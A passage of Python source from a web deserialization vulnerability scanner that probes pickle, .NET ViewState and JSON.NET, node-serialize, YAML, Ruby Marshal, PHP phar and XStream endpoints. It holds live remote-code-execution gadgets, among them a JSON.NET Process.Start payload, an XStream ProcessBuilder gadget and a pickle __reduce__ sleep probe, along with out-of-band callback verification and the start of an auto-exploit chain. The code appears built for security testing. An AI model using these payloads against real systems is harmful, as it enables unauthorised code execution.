                            evidence=self._extract_evidence(body, evidence_pat),
                            confidence=min(0.55 + 0.15 * len(matches), 0.95),
                        ))
                        logger.warning(f"[DESER][Pickle] Param '{pname}' error-detected with {payload_name} @ {url}")
                        break

            # Cookie injection for pickle (Flask session cookies often use pickle)
            cookie_names = ["session", "data", "user", "token", "state"]
            for cname in cookie_names:
                for payload_name, payload_b64 in payloads[:2]:
                    resp = await self._safe_request(
                        session, "GET", url,
                        cookies={cname: payload_b64},
                    )
                    if not resp:
                        continue

                    body, status, elapsed = resp
                    matches = self._match_patterns(body, PICKLE_ERRORS)
                    if matches:
                        evidence_pat = next(
                            (p for p in PICKLE_ERRORS if p.search(body)),
                            PICKLE_ERRORS[0],
                        )
                        results.append(DeserResult(
                            url=url,
                            technique="python_pickle",
                            injection_point="cookie",
                            payload_used=f"cookie '{cname}' = {payload_name}",
                            evidence=self._extract_evidence(body, evidence_pat),
                            confidence=min(0.55 + 0.15 * len(matches), 0.90),
                        ))
                        logger.warning(f"[DESER][Pickle] Cookie '{cname}' vulnerable @ {url}")
                        break

        except Exception as exc:
            logger.debug(f"[DESER][Pickle] Error scanning {url}: {exc}")

    # ──────────────────────────────────────────────────────────────
    # 4. .NET ViewState
    # ──────────────────────────────────────────────────────────────

    async def _check_dotnet_viewstate(
        self,
        url: str,
        session: aiohttp.ClientSession,
        results: List[DeserResult],
    ) -> None:
        """Detect insecure .NET ViewState deserialization."""
        try:
            resp = await self._safe_request(session, "GET", url)
            if not resp:
                return

            body, status, _ = resp

            # Check for __VIEWSTATE presence
            vs_match = VIEWSTATE_VALUE_PATTERN.search(body)
            if not vs_match:
                return

            viewstate_value = vs_match.group(1)
            has_generator = bool(VIEWSTATE_GEN_PATTERN.search(body))

            logger.info(f"[DESER][ViewState] Found __VIEWSTATE on {url}")

            # Check if ViewState MAC is disabled by tampering with the value
            # If the app accepts a modified ViewState without error, MAC is likely disabled
            tampered_vs = self._tamper_viewstate(viewstate_value)
            if not tampered_vs:
                return

            # Build POST data with tampered ViewState
            # Extract form action if available
            form_action = url
            action_match = re.search(r'<form[^>]*action="([^"]*)"', body, re.I)
            if action_match:
                form_action = urljoin(url, action_match.group(1))

            post_parts: Dict[str, str] = {"__VIEWSTATE": tampered_vs}
            gen_match = VIEWSTATE_GEN_VALUE_PATTERN.search(body)
            if gen_match:
                post_parts["__VIEWSTATEGENERATOR"] = gen_match.group(1)

            # Extract __EVENTVALIDATION if present
            ev_match = re.search(
                r'name="__EVENTVALIDATION"\s+(?:id="[^"]*"\s+)?value="([^"]*)"',
                body, re.I,
            )
            if ev_match:
                post_parts["__EVENTVALIDATION"] = ev_match.group(1)

            post_data = urlencode(post_parts)
            tamper_resp = await self._safe_request(
                session, "POST", form_action,
                data=post_data,
                headers={"Content-Type": "application/x-www-form-urlencoded"},
            )

            if tamper_resp:
                tamper_body, tamper_status, _ = tamper_resp

                # If no error on tampered ViewState, MAC validation may be off
                mac_errors = [
                    re.compile(r'viewstate MAC', re.I),
                    re.compile(r'validation of viewstate MAC', re.I),
                    re.compile(r'System\.Web\.HttpException', re.I),
                    re.compile(r'Invalid ViewState', re.I),
                    re.compile(r'viewstateuserkey', re.I),
                ]
                has_mac_error = any(p.search(tamper_body) for p in mac_errors)

                if not has_mac_error and tamper_status < 500:
                    # ViewState accepted without MAC validation — dangerous
                    results.append(DeserResult(
                        url=url,
                        technique="dotnet_viewstate",
                        injection_point="parameter",
                        payload_used=f"Tampered __VIEWSTATE accepted (status {tamper_status})",
                        evidence=(
                            f"__VIEWSTATE found (len={len(viewstate_value)}), "
                            f"generator={'yes' if has_generator else 'no'}, "
                            f"tampered ViewState accepted without MAC error"
                        ),
                        confidence=0.80,
                    ))
                    logger.warning(f"[DESER][ViewState] MAC validation likely disabled @ {url}")
                elif has_mac_error:
                    # MAC is enabled but ViewState is present — lower confidence info
                    results.append(DeserResult(
                        url=url,
                        technique="dotnet_viewstate",
                        injection_point="parameter",
                        payload_used="ViewState MAC tamper test",
                        evidence=(
                            f"__VIEWSTATE present (len={len(viewstate_value)}), "
                            f"MAC validation appears enabled (tamper rejected)"
                        ),
                        confidence=0.20,
                    ))
                else:
                    # Server returned 500 — might still be processing the serialized data
                    results.append(DeserResult(
                        url=url,
                        technique="dotnet_viewstate",
                        injection_point="parameter",
                        payload_used="ViewState tamper -> 500 error",
                        evidence=(
                            f"__VIEWSTATE present, tampered value caused HTTP 500. "
                            f"Server may be deserializing ViewState (error-based hint)."
                        ),
                        confidence=0.50,
                    ))

        except Exception as exc:
            logger.debug(f"[DESER][ViewState] Error scanning {url}: {exc}")

    def _tamper_viewstate(self, viewstate: str) -> Optional[str]:
        """Tamper with a ViewState value by flipping bytes in the decoded data."""
        try:
            raw = base64.b64decode(viewstate)
            if len(raw) < 4:
                return None
            # Flip a few bytes near the end (where MAC would be) to test validation
            tampered = bytearray(raw)
            for i in range(max(0, len(tampered) - 20), len(tampered)):
                tampered[i] ^= 0xFF
            return base64.b64encode(bytes(tampered)).decode()
        except Exception:
            # If it's not valid base64, try URL-safe base64
            try:
                raw = base64.urlsafe_b64decode(viewstate + "==")
                tampered = bytearray(raw)
                for i in range(max(0, len(tampered) - 20), len(tampered)):
                    tampered[i] ^= 0xFF
                return base64.urlsafe_b64encode(bytes(tampered)).decode()
            except Exception:
                return None

    # ──────────────────────────────────────────────────────────────
    # 5. Node.js serialize
    # ──────────────────────────────────────────────────────────────

    async def _check_node_serialize(
        self,
        url: str,
        session: aiohttp.ClientSession,
        params: Dict[str, List[str]],
        results: List[DeserResult],
    ) -> None:
        """Detect Node.js deserialization (node-serialize / funcster)."""
        try:
            # Passive: check existing params for ND_FUNC pattern
            for pname, pvals in params.items():
                for val in pvals:
                    if NODE_SERIALIZE_PATTERN.search(val):
                        results.append(DeserResult(
                            url=url,
                            technique="node_serialize",
                            injection_point="parameter",
                            payload_used=f"(passive) param '{pname}' contains ND_FUNC pattern",
                            evidence=f"Value: {val[:200]}",
                            confidence=0.90,
                        ))

            # Active injection into params
            payloads = _node_serialize_payloads()
            for pname in params:
                for payload_name, payload_str in payloads:
                    test_url = self._build_url_with_param(url, pname, payload_str, params)
                    resp = await self._safe_request(session, "GET", test_url)
                    if not resp:
                        continue

                    body, status, elapsed = resp
                    matches = self._match_patterns(body, NODE_DESER_ERRORS)
                    if matches:
                        evidence_pat = next(
                            (p for p in NODE_DESER_ERRORS if p.search(body)),
                            NODE_DESER_ERRORS[0],
                        )
                        results.append(DeserResult(
                            url=url,
                            technique="node_serialize",
                            injection_point="parameter",
                            payload_used=f"param '{pname}' = {payload_name}",
                            evidence=self._extract_evidence(body, evidence_pat),
                            confidence=min(0.5 + 0.15 * len(matches), 0.90),
                        ))
                        logger.warning(f"[DESER][Node] Param '{pname}' error-detected @ {url}")
                        break

            # Test via POST with JSON body (Node.js apps often accept JSON)
            for payload_name, payload_str in payloads:
                resp = await self._safe_request(
                    session, "POST", url,
                    data=payload_str,
                    headers={"Content-Type": "application/json"},
                )
                if not resp:
                    continue

                body, status, elapsed = resp
                matches = self._match_patterns(body, NODE_DESER_ERRORS)
                if matches:
                    evidence_pat = next(
                        (p for p in NODE_DESER_ERRORS if p.search(body)),
                        NODE_DESER_ERRORS[0],
                    )
                    results.append(DeserResult(
                        url=url,
                        technique="node_serialize",
                        injection_point="body",
                        payload_used=f"POST JSON body = {payload_name}",
                        evidence=self._extract_evidence(body, evidence_pat),
                        confidence=min(0.5 + 0.15 * len(matches), 0.90),
                    ))
                    logger.warning(f"[DESER][Node] POST JSON body error-detected @ {url}")
                    break

            # Cookie injection
            cookie_names = ["session", "profile", "data", "user", "token"]
            for cname in cookie_names:
                for payload_name, payload_str in payloads[:2]:
                    resp = await self._safe_request(
                        session, "GET", url,
                        cookies={cname: payload_str},
                    )
                    if not resp:
                        continue

                    body, status, elapsed = resp
                    matches = self._match_patterns(body, NODE_DESER_ERRORS)
                    if matches:
                        evidence_pat = next(
                            (p for p in NODE_DESER_ERRORS if p.search(body)),
                            NODE_DESER_ERRORS[0],
                        )
                        results.append(DeserResult(
                            url=url,
                            technique="node_serialize",
                            injection_point="cookie",
                            payload_used=f"cookie '{cname}' = {payload_name}",
                            evidence=self._extract_evidence(body, evidence_pat),
                            confidence=min(0.5 + 0.15 * len(matches), 0.85),
                        ))
                        logger.warning(f"[DESER][Node] Cookie '{cname}' vulnerable @ {url}")
                        break

        except Exception as exc:
            logger.debug(f"[DESER][Node] Error scanning {url}: {exc}")

    # ──────────────────────────────────────────────────────────────
    # 6. YAML Deserialization
    # ──────────────────────────────────────────────────────────────

    async def _check_yaml_deser(
        self,
        url: str,
        session: aiohttp.ClientSession,
        params: Dict[str, List[str]],
        results: List[DeserResult],
    ) -> None:
        """Detect YAML deserialization on YAML-accepting endpoints."""
        try:
            payloads = _yaml_payloads()

            # Strategy 1: POST with YAML content type
            for content_type in YAML_CONTENT_TYPES:
                for payload_name, payload_str in payloads:
                    resp = await self._safe_request(
                        session, "POST", url,
                        data=payload_str,
                        headers={"Content-Type": content_type},
                    )
                    if not resp:
                        continue

                    body, status, elapsed = resp

                    # Check for YAML-specific errors
                    matches = self._match_patterns(body, YAML_ERRORS)
                    if matches:
                        evidence_pat = next(
                            (p for p in YAML_ERRORS if p.search(body)),
                            YAML_ERRORS[0],
                        )
                        results.append(DeserResult(
                            url=url,
                            technique="yaml_load",
                            injection_point="body",
                            payload_used=f"POST ({content_type}) = {payload_name}: {payload_str[:60]}",
                            evidence=self._extract_evidence(body, evidence_pat),
                            confidence=min(0.55 + 0.15 * len(matches), 0.90),
                        ))
                        logger.warning(
                            f"[DESER][YAML] POST body triggered {len(matches)} "
                            f"error(s) with {payload_name} @ {url}"
                        )
                        return  # one finding is enough for YAML POST

                    # Check for successful deserialization (e.g., response reflects deserialized value)
                    if payload_name == "yaml_python_apply" and "42" in body and status == 200:
                        results.append(DeserResult(
                            url=url,
                            technique="yaml_load",
                            injection_point="body",
                            payload_used=f"POST ({content_type}) = {payload_name}",
                            evidence="YAML !!python/object/apply:builtins.int deserialized successfully — value 42 reflected",
                            confidence=0.85,
                        ))
                        logger.warning(f"[DESER][YAML] Unsafe YAML load confirmed @ {url}")
                        return

            # Strategy 2: inject YAML into parameters (some apps parse YAML from params)
            for pname in params:
                for payload_name, payload_str in payloads[:3]:  # limit
                    test_url = self._build_url_with_param(url, pname, payload_str, params)
                    resp = await self._safe_request(session, "GET", test_url)
                    if not resp:
                        continue

                    body, status, elapsed = resp
                    matches = self._match_patterns(body, YAML_ERRORS)
                    if matches:
                        evidence_pat = next(
                            (p for p in YAML_ERRORS if p.search(body)),
                            YAML_ERRORS[0],
                        )
                        results.append(DeserResult(
                            url=url,
                            technique="yaml_load",
                            injection_point="parameter",
                            payload_used=f"param '{pname}' = {payload_name}",
                            evidence=self._extract_evidence(body, evidence_pat),
                            confidence=min(0.45 + 0.15 * len(matches), 0.85),
                        ))
                        logger.warning(f"[DESER][YAML] Param '{pname}' YAML-error @ {url}")
                        break

        except Exception as exc:
            logger.debug(f"[DESER][YAML] Error scanning {url}: {exc}")

    # ──────────────────────────────────────────────────────────────
    # 7. Ruby Marshal
    # ──────────────────────────────────────────────────────────────

    async def _check_ruby_marshal(
        self,
        url: str,
        session: aiohttp.ClientSession,
        params: Dict[str, List[str]],
        results: List[DeserResult],
    ) -> None:
        """Detect Ruby Marshal deserialization in cookies and parameters."""
        try:
            # Passive: check params for Ruby Marshal base64 prefix
            for pname, pvals in params.items():
                for val in pvals:
                    if val.startswith(RUBY_MARSHAL_B64_PREFIX):
                        results.append(DeserResult(
                            url=url,
                            technique="ruby_marshal",
                            injection_point="parameter",
                            payload_used=f"(passive) param '{pname}' contains Ruby Marshal prefix BAg",
                            evidence="Parameter value starts with Ruby Marshal magic bytes (\\x04\\x08 base64)",
                            confidence=0.75,
                        ))
                        logger.warning(f"[DESER][Ruby] Passive: param '{pname}' @ {url}")

            payloads = _ruby_marshal_payloads()

            # Cookie injection (Ruby on Rails session cookies often use Marshal)
            cookie_names = ["_session_id", "_session", "rack.session", "session", "user_session"]
            for cname in cookie_names:
                for payload_name, payload_b64 in payloads:
                    resp = await self._safe_request(
                        session, "GET", url,
                        cookies={cname: payload_b64},
                    )
                    if not resp:
                        continue

                    body, status, elapsed = resp
                    matches = self._match_patterns(body, RUBY_MARSHAL_ERRORS)
                    if matches:
                        evidence_pat = next(
                            (p for p in RUBY_MARSHAL_ERRORS if p.search(body)),
                            RUBY_MARSHAL_ERRORS[0],
                        )
                        results.append(DeserResult(
                            url=url,
                            technique="ruby_marshal",
                            injection_point="cookie",
                            payload_used=f"cookie '{cname}' = {payload_name}",
                            evidence=self._extract_evidence(body, evidence_pat),
                            confidence=min(0.55 + 0.15 * len(matches), 0.90),
                        ))
                        logger.warning(f"[DESER][Ruby] Cookie '{cname}' vulnerable @ {url}")
                        break

            # Param injection
            for pname in params:
                for payload_name, payload_b64 in payloads[:3]:
                    test_url = self._build_url_with_param(url, pname, payload_b64, params)
                    resp = await self._safe_request(session, "GET", test_url)
                    if not resp:
                        continue

                    body, status, elapsed = resp
                    matches = self._match_patterns(body, RUBY_MARSHAL_ERRORS)
                    if matches:
                        evidence_pat = next(
                            (p for p in RUBY_MARSHAL_ERRORS if p.search(body)),
                            RUBY_MARSHAL_ERRORS[0],
                        )
                        results.append(DeserResult(
                            url=url,
                            technique="ruby_marshal",
                            injection_point="parameter",
                            payload_used=f"param '{pname}' = {payload_name}",
                            evidence=self._extract_evidence(body, evidence_pat),
                            confidence=min(0.50 + 0.15 * len(matches), 0.85),
                        ))
                        logger.warning(f"[DESER][Ruby] Param '{pname}' error-detected @ {url}")
                        break

            # Check baseline response body for Ruby Marshal patterns
            resp = await self._safe_request(session, "GET", url)
            if resp:
                body, status, _ = resp
                if RUBY_MARSHAL_B64_PREFIX in body:
                    b64_in_body = re.search(
                        r'(?:value|data|session)=["\']?(BAg[A-Za-z0-9+/=]+)', body
                    )
                    if b64_in_body:
                        results.append(DeserResult(
                            url=url,
                            technique="ruby_marshal",
                            injection_point="body",
                            payload_used="(passive) response body contains Ruby Marshal base64",
                            evidence=f"Found Marshal data in response: {b64_in_body.group(0)[:200]}",
                            confidence=0.60,
                        ))

        except Exception as exc:
            logger.debug(f"[DESER][Ruby] Error scanning {url}: {exc}")

    # ──────────────────────────────────────────────────────────────────
    # PHP Phar Deserialization (phar:// wrapper)
    # ──────────────────────────────────────────────────────────────────

    PHAR_ERRORS: List[re.Pattern] = [
        re.compile(r'phar error', re.I),
        re.compile(r'RecursiveDirectoryIterator', re.I),
        re.compile(r'PharData', re.I),
        re.compile(r'Phar::mapPhar', re.I),
        re.compile(r'is not a valid phar', re.I),
        re.compile(r'phar:\/\/', re.I),
        re.compile(r'UnexpectedValueException.*phar', re.I),
        re.compile(r'__wakeup', re.I),
    ]

    async def _check_php_phar(
        self, url: str, session: aiohttp.ClientSession,
        params: Dict[str, List[str]], results: List[DeserResult],
    ):
        """Test PHP Phar deserialization via phar:// stream wrapper.

        If file-related functions (file_exists, is_dir, fopen, etc.) process
        user input, injecting phar:// triggers deserialization of the Phar's
        metadata, even on non-.phar files (polyglot JPEG/Phar).
        """
        try:
            phar_payloads = [
                ("phar_basic", "phar://test.phar/test"),
                ("phar_jpg", "phar://uploads/avatar.jpg/test"),
                ("phar_relative", "phar://../uploads/test.phar"),
                ("phar_encoded", "phar%3A%2F%2Ftest.phar%2Ftest"),
                ("phar_null", "phar://test.phar\x00.jpg"),
            ]

            # File-related parameter names more likely to trigger
            file_params = {'file', 'path', 'filename', 'img', 'image', 'src',
                           'source', 'include', 'dir', 'document', 'folder',
                           'template', 'page', 'load', 'read', 'fetch'}

            # Prioritize file-related params
            sorted_params = sorted(
                params.keys(),
                key=lambda p: 0 if p.lower() in file_params else 1,
            )

            for pname in sorted_params[:4]:
                for payload_name, payload in phar_payloads:
                    test_url = self._build_url_with_param(url, pname, payload, params)
                    resp = await self._safe_request(session, "GET", test_url)
                    if not resp:
                        continue

                    body, status, elapsed = resp
                    matches = self._match_patterns(body, self.PHAR_ERRORS)
                    if matches:
                        evidence_pat = next(
                            (p for p in self.PHAR_ERRORS if p.search(body)),
                            self.PHAR_ERRORS[0],
                        )
                        results.append(DeserResult(
                            url=url,
                            technique="php_phar",
                            injection_point="parameter",
                            payload_used=f"param '{pname}' = {payload_name}",
                            evidence=self._extract_evidence(body, evidence_pat),
                            confidence=min(0.60 + 0.15 * len(matches), 0.90),
                        ))
                        logger.warning(f"[DESER][Phar] Param '{pname}' triggered phar error @ {url}")
                        return  # One finding per URL is enough

            # Also try POST body
            for payload_name, payload in phar_payloads[:2]:
                for ct in ["application/x-www-form-urlencoded"]:
                    resp = await self._safe_request(
                        session, "POST", url,
                        headers={"Content-Type": ct},
                        data=f"file={quote(payload)}",
                    )
                    if not resp:
                        continue
                    body, status, elapsed = resp
                    matches = self._match_patterns(body, self.PHAR_ERRORS)
                    if matches:
                        evidence_pat = next(
                            (p for p in self.PHAR_ERRORS if p.search(body)),
                            self.PHAR_ERRORS[0],
                        )
                        results.append(DeserResult(
                            url=url,
                            technique="php_phar",
                            injection_point="body",
                            payload_used=f"POST file={payload_name}",
                            evidence=self._extract_evidence(body, evidence_pat),
                            confidence=min(0.55 + 0.15 * len(matches), 0.85),
                        ))
                        return

        except Exception as exc:
            logger.debug(f"[DESER][Phar] Error scanning {url}: {exc}")

    # ──────────────────────────────────────────────────────────────────
    # .NET JSON.NET TypeNameHandling + BinaryFormatter
    # ──────────────────────────────────────────────────────────────────

    DOTNET_JSON_ERRORS: List[re.Pattern] = [
        re.compile(r'Newtonsoft\.Json\.JsonSerializationException', re.I),
        re.compile(r'TypeNameHandling', re.I),
        re.compile(r'System\.Runtime\.Serialization', re.I),
        re.compile(r'BinaryFormatter', re.I),
        re.compile(r'ObjectStateFormatter', re.I),
        re.compile(r'SerializationException', re.I),
        re.compile(r'\$type.*System\.', re.I),
        re.compile(r'Type.*is not resolved', re.I),
        re.compile(r'JsonReaderException', re.I),
    ]

    async def _check_dotnet_json(
        self, url: str, session: aiohttp.ClientSession,
        params: Dict[str, List[str]], results: List[DeserResult],
    ):
        """Test .NET JSON.NET TypeNameHandling.Auto and BinaryFormatter deserialization.

        JSON.NET with TypeNameHandling.Auto allows $type key to instantiate
        arbitrary types. BinaryFormatter uses AAEAAAD base64 magic.
        """
        try:
            # JSON.NET $type injection payloads
            json_payloads = [
                ("jsonnet_objectdataprovider", '{"$type":"System.Windows.Data.ObjectDataProvider, PresentationFramework","ObjectInstance":{"$type":"System.Diagnostics.Process, System"},"MethodName":"Start"}'),
                ("jsonnet_typeconfuse", '{"$type":"System.Data.DataSet, System.Data","Tables":[{"TableName":"test"}]}'),
                ("jsonnet_identity", '{"$type":"System.Security.Principal.WindowsIdentity, mscorlib","System.Security.ClaimsIdentity.actor":"test"}'),
                ("jsonnet_probe", '{"$type":"System.String, mscorlib","$value":"deser_probe"}'),
            ]

            # BinaryFormatter magic (AAEAAAD) base64 payloads
            bf_magic = base64.b64encode(bytes.fromhex("00010000")).decode()  # minimal header
            bf_payloads = [
                ("binaryformatter_probe", "AAEAAAD/////"),  # truncated .NET binary
            ]

            # Test JSON body with $type
            for payload_name, payload in json_payloads:
                resp = await self._safe_request(
                    session, "POST", url,
                    headers={"Content-Type": "application/json"},
                    data=payload,
                )
                if not resp:
                    continue
                body, status, elapsed = resp
                matches = self._match_patterns(body, self.DOTNET_JSON_ERRORS)
                if matches:
                    evidence_pat = next(
                        (p for p in self.DOTNET_JSON_ERRORS if p.search(body)),
                        self.DOTNET_JSON_ERRORS[0],
                    )
                    results.append(DeserResult(
                        url=url,
                        technique="dotnet_json_typename",
                        injection_point="body",
                        payload_used=payload_name,
                        evidence=self._extract_evidence(body, evidence_pat),
                        confidence=min(0.65 + 0.15 * len(matches), 0.95),
                    ))
                    logger.warning(f"[DESER][.NET JSON] TypeNameHandling detected @ {url}")
                    return

            # Test BinaryFormatter in parameters
            for pname in list(params.keys())[:3]:
                for payload_name, payload in bf_payloads:
                    test_url = self._build_url_with_param(url, pname, payload, params)
                    resp = await self._safe_request(session, "GET", test_url)
                    if not resp:
                        continue
                    body, status, elapsed = resp
                    matches = self._match_patterns(body, self.DOTNET_JSON_ERRORS)
                    if matches:
                        evidence_pat = next(
                            (p for p in self.DOTNET_JSON_ERRORS if p.search(body)),
                            self.DOTNET_JSON_ERRORS[0],
                        )
                        results.append(DeserResult(
                            url=url,
                            technique="dotnet_binaryformatter",
                            injection_point="parameter",
                            payload_used=f"param '{pname}' = {payload_name}",
                            evidence=self._extract_evidence(body, evidence_pat),
                            confidence=min(0.55 + 0.15 * len(matches), 0.85),
                        ))
                        return

        except Exception as exc:
            logger.debug(f"[DESER][.NET JSON] Error scanning {url}: {exc}")

    # ──────────────────────────────────────────────────────────────────
    # Java XStream Deserialization
    # ──────────────────────────────────────────────────────────────────

    XSTREAM_ERRORS: List[re.Pattern] = [
        re.compile(r'com\.thoughtworks\.xstream', re.I),
        re.compile(r'XStreamException', re.I),
        re.compile(r'CannotResolveClassException', re.I),
        re.compile(r'ConversionException', re.I),
        re.compile(r'No such type', re.I),
        re.compile(r'ForbiddenClassException', re.I),
    ]

    async def _check_java_xstream(
        self, url: str, session: aiohttp.ClientSession,
        params: Dict[str, List[str]], results: List[DeserResult],
    ):
        """Test Java XStream XML deserialization.

        XStream deserializes XML into Java objects. Gadgets use
        <sorted-set>, <dynamic-proxy>, <java.util.PriorityQueue> etc.
        """
        try:
            xstream_payloads = [
                ("xstream_sorted_set", '<sorted-set><string>test</string><dynamic-proxy><interface>java.lang.Comparable</interface><handler class="java.beans.EventHandler"><target class="java.lang.ProcessBuilder"><command><string>id</string></command></target><action>start</action></handler></dynamic-proxy></sorted-set>'),
                ("xstream_contact", '<contact><name>test</name></contact>'),
                ("xstream_probe", '<object-stream><string>deser_probe</string></object-stream>'),
            ]

            xml_cts = [
                "application/xml",
                "text/xml",
                "application/x-www-form-urlencoded",
            ]

            for payload_name, payload in xstream_payloads:
                for ct in xml_cts[:2]:  # Try XML content types
                    resp = await self._safe_request(
                        session, "POST", url,
                        headers={"Content-Type": ct},
                        data=payload,
                    )
                    if not resp:
                        continue
                    body, status, elapsed = resp
                    matches = self._match_patterns(body, self.XSTREAM_ERRORS + JAVA_DESER_ERRORS)
                    if matches:
                        evidence_pat = next(
                            (p for p in self.XSTREAM_ERRORS + JAVA_DESER_ERRORS if p.search(body)),
                            self.XSTREAM_ERRORS[0],
                        )
                        results.append(DeserResult(
                            url=url,
                            technique="java_xstream",
                            injection_point="body",
                            payload_used=f"{payload_name} (CT: {ct})",
                            evidence=self._extract_evidence(body, evidence_pat),
                            confidence=min(0.60 + 0.15 * len(matches), 0.90),
                        ))
                        logger.warning(f"[DESER][XStream] XML deser detected @ {url}")
                        return

        except Exception as exc:
            logger.debug(f"[DESER][XStream] Error scanning {url}: {exc}")
    # ══════════════════════════════════════════════════════════════
    #  v2.0  OOB CALLBACK RCE VERIFICATION
    # ══════════════════════════════════════════════════════════════

    async def _verify_rce_oob(
        self, url: str, session: aiohttp.ClientSession, finding: DeserResult,
    ) -> Optional[DeserResult]:
        """Send OOB callback payloads to confirm RCE for a detected deser vuln.

        For each technique type, we inject payloads that trigger DNS/HTTP
        callbacks if the deserialized data is actually executed. The actual
        callback check is done by the OOB infrastructure (interact.sh /
        custom HTTP server) outside this scanner.
        """
        if not self.oob_callback_url and not self.oob_callback_domain:
            return None

        technique = finding.technique
        oob_templates = self._OOB_PAYLOADS.get(technique, [])
        if not oob_templates:
            return None

        token = uuid.uuid4().hex[:12]
        cb_url = self.oob_callback_url or ""
        cb_domain = self.oob_callback_domain or ""

        for payload_name, payload_tpl in oob_templates:
            try:
                payload = payload_tpl.format(
                    token=token, cb_domain=cb_domain, cb_url=cb_url,
                )

                # Determine injection method from original finding
                if finding.injection_point in ("body", "parameter"):
                    if technique in ("node_serialize", "dotnet_json_typename"):
                        resp = await self._safe_request(
                            session, "POST", url,
                            data=payload,
                            headers={"Content-Type": "application/json"},
                        )
                    elif technique in ("java_xstream",):
                        resp = await self._safe_request(
                            session, "POST", url,
                            data=payload,
                            headers={"Content-Type": "application/xml"},
                        )
                    elif technique in ("yaml_load",):
                        resp = await self._safe_request(
                            session, "POST", url,
                            data=payload,
                            headers={"Content-Type": "application/x-yaml"},
                        )
                    elif technique in ("python_pickle",):
                        # Pickle payloads must be base64-encoded
                        p_bytes = payload.encode("latin-1")
                        p_b64 = base64.b64encode(p_bytes).decode()
                        parsed = urlparse(url)
                        params = parse_qs(parsed.query, keep_blank_values=True)
                        if params:
                            pname = next(iter(params))
                            test_url = self._build_url_with_param(url, pname, p_b64, params)
                            resp = await self._safe_request(session, "GET", test_url)
                        else:
                            resp = await self._safe_request(
                                session, "POST", url, data=p_b64,
                            )
                    else:
                        parsed = urlparse(url)
                        params = parse_qs(parsed.query, keep_blank_values=True)
                        if params:
                            pname = next(iter(params))
                            test_url = self._build_url_with_param(url, pname, payload, params)
                            resp = await self._safe_request(session, "GET", test_url)
                        else:
                            resp = await self._safe_request(
                                session, "POST", url, data=payload,
                            )
                elif finding.injection_point == "cookie":
                    cname = "session"  # Default cookie name
                    resp = await self._safe_request(
                        session, "GET", url, cookies={cname: payload},
                    )
                else:
                    continue

                if not resp:
                    continue

                body, status, elapsed = resp

                # OOB is async — we can't confirm from response alone.
                # Mark as potential RCE if no explicit blocking occurred.
                blocked_sigs = ["blocked", "forbidden", "firewall", "waf"]
                if status < 500 and not any(s in body.lower() for s in blocked_sigs):
                    logger.info(
                        f"[DESER][OOB] Sent {payload_name} callback, token={token} "
                        f"target={url} — check OOB server"
                    )
                    return DeserResult(
                        url=url,
                        technique=technique,
                        injection_point=finding.injection_point,
                        payload_used=f"OOB: {payload_name}",
                        evidence=f"OOB callback sent, token={token}, check {cb_domain or cb_url}",
                        confidence=0.50,
                        rce_confirmed=False,
                        severity="high",
                    )

            except Exception as exc:
                logger.debug(f"[DESER][OOB] {payload_name} error: {exc}")

        return None

    # ══════════════════════════════════════════════════════════════
    #  v2.0  TIME-BASED BLIND RCE VERIFICATION
    # ══════════════════════════════════════════════════════════════

    async def _verify_rce_timebased(
        self, url: str, session: aiohttp.ClientSession, finding: DeserResult,
    ) -> Optional[DeserResult]:
        """Confirm RCE via time-based sleep payloads.

        If injecting a sleep gadget causes a measurable delay (>= expected
        delay * 0.8), we confirm the deserialization leads to code execution.
        """
        technique = finding.technique
        time_templates = self._TIME_PAYLOADS.get(technique, [])
        if not time_templates:
            return None

        # Measure baseline
        baseline_resp = await self._safe_request(session, "GET", url)
        if not baseline_resp:
            return None
        _, _, baseline_time = baseline_resp

        for payload_name, payload_tpl, expected_delay in time_templates:
            try:
                # Build the time payload
                if technique == "python_pickle" and payload_tpl is None:
                    # Dynamically build a pickle that calls time.sleep(5)
                    import pickle
                    import io

                    class SleepProbe:
                        def __reduce__(self):
                            return (time.sleep, (5,))

                    buf = io.BytesIO()
                    pickle.dump(SleepProbe(), buf, protocol=2)
                    payload = base64.b64encode(buf.getvalue()).decode()
                elif technique == "node_serialize":
                    payload = payload_tpl
                else:
                    payload = payload_tpl

                # Inject the payload via the same injection point
                start = time.monotonic()

                if finding.injection_point in ("body", "parameter"):
                    if technique == "node_serialize":
                        resp = await self._safe_request(
                            session, "POST", url,
                            data=payload,
                            headers={"Content-Type": "application/json"},
                        )
                    elif technique == "yaml_load":
                        resp = await self._safe_request(
                            session, "POST", url,
                            data=payload,
                            headers={"Content-Type": "application/x-yaml"},
                        )
                    elif technique == "python_pickle":
                        parsed = urlparse(url)
                        params = parse_qs(parsed.query, keep_blank_values=True)
                        if params:
                            pname = next(iter(params))
                            test_url = self._build_url_with_param(url, pname, payload, params)
                            resp = await self._safe_request(session, "GET", test_url)
                        else:
                            resp = await self._safe_request(session, "POST", url, data=payload)
                    else:
                        parsed = urlparse(url)
                        params = parse_qs(parsed.query, keep_blank_values=True)
                        if params:
                            pname = next(iter(params))
                            test_url = self._build_url_with_param(url, pname, payload, params)
                            resp = await self._safe_request(session, "GET", test_url)
                        else:
                            resp = await self._safe_request(session, "POST", url, data=payload)
                elif finding.injection_point == "cookie":
                    resp = await self._safe_request(
                        session, "GET", url, cookies={"session": payload},
                    )
                else:
                    continue

                elapsed_total = time.monotonic() - start

                if not resp:
                    # Timeout itself could be evidence of sleep
                    if elapsed_total >= expected_delay * 0.8:
                        logger.info(
                            f"[DESER][Time] {payload_name} caused timeout "
                            f"({elapsed_total:.1f}s >= {expected_delay}s) @ {url}"
                        )
                        return DeserResult(
                            url=url,
                            technique=technique,
                            injection_point=finding.injection_point,
                            payload_used=f"Time-based: {payload_name}",
                            evidence=f"Sleep payload caused {elapsed_total:.1f}s delay (expected {expected_delay}s)",
                            confidence=0.85,
                            rce_confirmed=True,
                            severity="critical",
                        )
                    continue

                _, _, resp_time = resp
                actual_delay = resp_time - baseline_time

                if actual_delay >= expected_delay * 0.8:
                    logger.success(
                        f"[DESER][Time] RCE confirmed: {payload_name} caused "
                        f"{actual_delay:.1f}s delay (baseline {baseline_time:.1f}s) @ {url}"
                    )
                    return DeserResult(
                        url=url,
                        technique=technique,
                        injection_point=finding.injection_point,
                        payload_used=f"Time-based: {payload_name}",
                        evidence=f"Sleep delay: {actual_delay:.1f}s (baseline {baseline_time:.1f}s)",
                        confidence=0.90,
                        rce_confirmed=True,
                        severity="critical",
                    )

            except Exception as exc:
                logger.debug(f"[DESER][Time] {payload_name} error: {exc}")

        return None

    # ══════════════════════════════════════════════════════════════
    #  v2.0  AUTO-EXPLOIT CHAIN
    # ══════════════════════════════════════════════════════════════

    async def _auto_exploit_chain(
